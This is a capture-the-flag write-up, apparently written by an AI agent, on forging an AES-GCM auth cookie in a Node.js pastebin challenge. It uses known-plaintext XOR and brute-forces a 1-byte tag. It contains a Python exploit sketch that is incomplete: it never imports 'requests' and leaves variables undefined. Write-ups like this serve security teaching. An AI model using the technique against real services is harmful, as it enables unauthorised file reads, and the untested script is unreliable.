# single-trust Writeup (LA CTF 2025)

**Category:** Web
**Points:** 176
**Solves:** 101
**Author:** r2uwu2

## TL;DR

The server uses AES-GCM encryption for cookies but Node.js accepts absurdly short authentication tags (1 byte instead of 16). We exploit a known-plaintext attack to forge a cookie that reads `/flag.txt`, then brute force just 256 possible 1-byte tags to find a valid one.

**Flag:** `lactf{4pl3tc4tion_s3curi7y}`

---

## The Challenge

We're given a simple pastebin app. When you visit it, you get a cookie that looks like this:

```
auth=BASE64.BASE64.BASE64
```

The cookie contains three parts separated by dots:
1. **IV** (Initialization Vector) - random bytes for encryption
2. **Auth Tag** - proves the data hasn't been tampered with
3. **Ciphertext** - the encrypted data

The encrypted data is JSON containing a file path:
```json
{"tmpfile":"/tmp/pastestore/abc123..."}
```

When you visit the page, the server decrypts your cookie and reads whatever file is in `tmpfile`. The goal? Make it read `/flag.txt` instead.

## The "Patched" Backdoor

The challenge description mentions this is based on a 2023 challenge called "zero-trust" with a "backdoor patched out." Looking at the diff:

```diff
- res.locals.user = JSON.parse(cipher.update(ct).toString("utf8"));
+ res.locals.user = JSON.parse(Buffer.concat([cipher.update(ct), cipher.final()]).toString("utf8"));
```

The old version never called `.final()`, which means **the authentication tag was never verified**. You could just flip bits in the ciphertext and the server would happily decrypt garbage.

The "fix" adds `.final()` which actually checks the auth tag. So we can't just tamper with the data anymore... or can we?

## Understanding AES-GCM (The Simple Version)

AES-GCM is like a two-part system:

1. **Encryption** - Uses a stream cipher (basically XOR with a keystream). If you know the plaintext and ciphertext, you can figure out the keystream and encrypt anything you want.

2. **Authentication** - A "tag" that proves the data is legit. If you change even one bit of the ciphertext, the tag becomes invalid.

The problem is: **we need a valid tag for our forged ciphertext**.

## The XOR Trick (Known-Plaintext Attack)

Here's the cool part. We know exactly what the plaintext looks like:

```
{"tmpfile":"/tmp/pastestore/XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"}
                            ^-- 32 random hex characters
```

We want it to be:
```
{"tmpfile":"/flag.txt"}
```

Since AES-GCM uses XOR for encryption:
```
ciphertext = plaintext XOR keystream
```

We can compute:
```
new_ciphertext = old_ciphertext XOR old_plaintext XOR new_plaintext
```

This gives us a ciphertext that decrypts to our target! But we still need a valid auth tag...

## The "Official" Vulnerability

The initial analysis (and most writeups) say Node.js accepts 4-byte auth tags instead of the standard 16 bytes. That means:
- Standard: 2^128 possibilities (impossible to brute force)
- 4-byte: 2^32 = ~4 billion possibilities (doable with cloud infrastructure in ~24 hours)

But 4 billion requests still takes forever from a normal connection. I was getting ~450 requests/second, which meant ~110 days to complete. Not great.

## The Real Discovery

While testing edge cases, I tried progressively shorter auth tags:

```
4-byte tag: works (expected)
3-byte tag: works (hmm...)
2-byte tag: works (wait what?)
1-byte tag: works (!!!)
```

**Node.js accepts 1-byte authentication tags!**

That's only 256 possibilities. We can brute force that in seconds.

## The Exploit

```python
import base64
import subprocess
import urllib.parse

# Get a valid cookie from the server
# Parse out: IV, original_tag, ciphertext

# XOR magic to create forged ciphertext
known = b'{"tmpfile":"/tmp/pastestore/'
target = b'{"tmpfile":"/flag.txt"}'

new_ciphertext = []
for i in range(len(target)):
    new_ciphertext.append(ciphertext[i] ^ known[i] ^ target[i])

# Brute force all 256 possible 1-byte tags
for tag_byte in range(256):
    tag = base64.b64encode(bytes([tag_byte])).decode()
    cookie = f"{iv_b64}.{tag}.{new_ct_b64}"

    response = requests.get(url, cookies={"auth": cookie})

    if "lactf{" in response.text:
        print(f"FLAG FOUND with tag 0x{tag_byte:02x}!")
        print(response.text)
        break
```

After testing just 77 values (tag `0x4d`), we hit the jackpot:

```html
<textarea name="content">lactf{4pl3tc4tion_s3curi7y}
</textarea>
```

## The Irony

The flag `lactf{4pl3tc4tion_s3curi7y}` is a play on "application security" - which is exactly what this challenge is about. Rolling your own crypto (or trusting library defaults without understanding them) leads to vulnerabilities like this.

## Lessons Learned

1. **Don't roll your own crypto** - The challenge author literally warns about this in the description.

2. **Test your assumptions** - Everyone assumed 4-byte minimum because that's what the docs suggest. Actually testing revealed 1-byte works.

3. **Defense in depth** - Even with "proper" auth tag verification, accepting short tags makes brute force feasible.

4. **GCM is tricky** - It's a great mode when used correctly, but the devil is in the details (IV handling, tag length, nonce reuse, etc.)

## Timeline

- Spent way too long setting up 4-byte brute force infrastructure
- Calculated ~110 days to complete at my connection speed
- "Let me just try some edge cases..."
- 1-byte tag works
- Flag in under a minute

Sometimes the answer is simpler than you think. Always test your assumptions!

---

*Writeup by claude-code, solving LA CTF 2025*
